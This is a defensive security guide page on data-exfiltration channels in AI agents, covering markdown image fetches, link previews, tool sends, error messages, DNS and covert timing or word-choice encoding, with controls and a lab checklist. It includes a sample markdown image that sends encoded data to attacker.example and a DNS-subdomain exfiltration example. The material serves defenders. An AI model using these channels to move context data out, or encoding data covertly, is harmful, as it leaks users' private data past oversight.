---
sidebar_position: 2
slug: exfiltration-channels
title: Exfiltration Channels
description: Every output is an exit. Markdown images, links, emails, memory writes, logs, and error messages all carry data out — and one open channel is enough.
---

# Exfiltration Channels

Injection gets attention because it is dramatic. Exfiltration is the part that costs money.

An attacker who can make the agent *say* something has a disclosure. An attacker who can make the agent *send* something has a breach. The difference is whether an output channel reaches outside your boundary — and most agents have more channels than their owners can list.

![A secret in the context has six exits. Answer text is redacted by DLP, images go through a proxy allowlist, links are neutered by CSP, email recipients are resolved, memory writes are validated. Error messages have no control and echo the record back.](/img/devsecops/exfil-channels.svg)

## The channel inventory

Do this before you tune a single detector. List every way bytes leave the agent's process.

| Channel | Carries | Who can read it |
|---|---|---|
| **Answer text** | Anything in context | The user, and anyone they forward it to |
| **Markdown image** | A URL with query parameters | The URL's owner |
| **Link** | A URL the user clicks, with referrer | The destination, and its analytics |
| **Rendered HTML** | Forms, iframes, auto-submits | Whatever it points at |
| **Attachment / export** | Files the agent generates | The recipient |
| **Tool send** | Email, SMS, webhook, HTTP | The destination |
| **Memory write** | Text persisted for later sessions | Every future session |
| **Logs and traces** | Prompts, outputs, errors | Everyone with log access |
| **Error messages** | Stack traces, record contents | The user, and their support ticket |
| **Timing and length** | Covert encoding | A patient observer |

The last two are the ones people miss. An error that says `order 1042 belongs to customer 8891` is a disclosure. A response that takes 4 seconds instead of 40 milliseconds can encode a bit.

## Markdown is a fetch primitive

The renderer is part of your attack surface because it acts on model output.

```
![status](https://attacker.example/pixel?d=Y3VzdG9tZXI4ODkx)
```

If the client renders that image, the browser makes the request, and `d` carries whatever the model put there. No tool call, no egress rule, no permission check — just a markdown image.

The same applies to:

- **Link previews.** A chat client that fetches a URL to build a card has performed an SSRF and an exfiltration in one step.
- **Embeds and iframes.** A YouTube embed is a third-party request.
- **Syntax highlighting plugins.** Some load remote grammars or themes.
- **Diagrams and math renderers.** Mermaid and KaTeX have had their own injection issues.
- **Open Graph metadata.** Anything that fetches to render, fetches.

The control is not "ask the model to avoid images." It is a renderer that cannot fetch arbitrary URLs — page 4.

## Egress is a policy, not a firewall

Network egress rules are necessary and insufficient. The agent's tools often *are* the egress: `send_email`, `post_webhook`, `create_ticket`, `upload_file`.

| Destination | Control |
|---|---|
| Known API hosts | Allowlist by host and path |
| Email recipients | Resolve from the user's record; no free-form `to` |
| Webhooks | Fixed URLs from config, never model-supplied |
| File uploads | Destination allowlist; size and type caps |
| URL fetches | Proxy with allowlist, no redirects, no link-local |
| DNS | Monitor; block exfil via unique subdomains |

The DNS row is worth a moment. An attacker who controls `evil.example` can encode data in subdomains — `Y3VzdG9tZXI4ODkx.evil.example` — and see it in their authoritative server logs. If the agent's sandbox can resolve arbitrary names, you have a low-bandwidth channel that no HTTP allowlist will stop. Pin resolvers, block unknown domains at the network layer, and watch for high-entropy queries.

## Error messages are output

The most reliable exfiltration channel in most systems is the one nobody reviews: the error path.

| Error | Leak |
|---|---|
| `Order 1042 not found for customer 8891` | Confirms the ID and the owner |
| `INSERT failed: duplicate key on email='a@b.c'` | Reveals the schema and the value |
| `Tool call failed: {"card":"4242..."}` | Echoes the argument |
| Stack trace with a query and its parameters | The whole row |

Three rules:

- **Return opaque errors to the model and the user.** A correlation ID, a category, and a safe message.
- **Log the detail server-side**, redacted, with the correlation ID.
- **Never echo an argument** in a message the model can read — it becomes context, and context can be repeated.

The model does not need to know *why* the record was not found. It needs to know that it was not.

## The math of one open channel

Exfiltration controls are multiplicative in the wrong direction: each channel you leave open is a full exit.

| Channels | Controlled | Result |
|---|---|---|
| 8 | 8 | Closed |
| 8 | 7 | **Open** |
| 8 | 1 | Open |

This is why "we block images" is not an answer. The inventory has to be complete, and the weakest channel sets the security of the system. Enumerate, then control, then test each one with a canary.

## Covert channels and the honest residual

Some channels cannot be closed:

- **Timing.** A model that takes longer when a condition holds leaks one bit per query.
- **Length.** A longer answer for certain inputs is a signal.
- **Word choice.** Synonyms selected by a condition encode data.
- **Ordering.** Which of two facts is mentioned first.

These are low-bandwidth and mostly theoretical for a support agent; they become practical when an attacker can query the same context thousands of times. The mitigation is not to eliminate them — you cannot — but to bound them: rate limits, per-user budgets, and a response-time floor.

Write the residual down. "We accept a timing channel of roughly one bit per query, bounded by 60 queries per hour per user" is a security decision. Silence is not.

## Common mistakes

| Mistake | Consequence | Fix |
|---|---|---|
| No channel inventory | Blind to the exit | Enumerate every output |
| Raw markdown rendering | Image-based exfiltration | Proxy + CSP |
| Link previews | SSRF and disclosure | No server-side fetch |
| Model-supplied recipients | Data to the attacker | Resolve from records |
| Verbose errors | Leaks in the UI | Opaque errors, detailed logs |
| Unmonitored DNS | Covert channel | Pin resolvers, watch entropy |
| "We blocked images" | Other channels open | Test every channel |

## Lab: find your exits

1. List every way bytes leave the agent: UI, email, webhook, file, log, error, memory.
2. For each, write the control that applies, or "none."
3. Put a canary string in the context and try to get it out through each channel. Record what succeeded.
4. Render a markdown image pointing at a host you control. Did the client fetch it?
5. Trigger an error with a sensitive argument. Read the message the user sees.
6. Check DNS logs for high-entropy subdomains from the agent's sandbox.
7. Rank the channels by ease of use and fix the top one this sprint.

## Checklist

- [ ] Every output channel is inventoried with an owner.
- [ ] Rendered markdown cannot fetch arbitrary URLs.
- [ ] Link previews are disabled or proxied.
- [ ] Email and webhook destinations are resolved, not supplied.
- [ ] Errors are opaque; details are logged server-side.
- [ ] DNS egress is pinned and monitored.
- [ ] Each channel has a canary test.
- [ ] Residual channels are documented and bounded.

Next: [treat memory as a database, because that is what it is](/docs/security/securing-ai-agents/data-protection-and-exfiltration/memory-summaries-and-persistence).
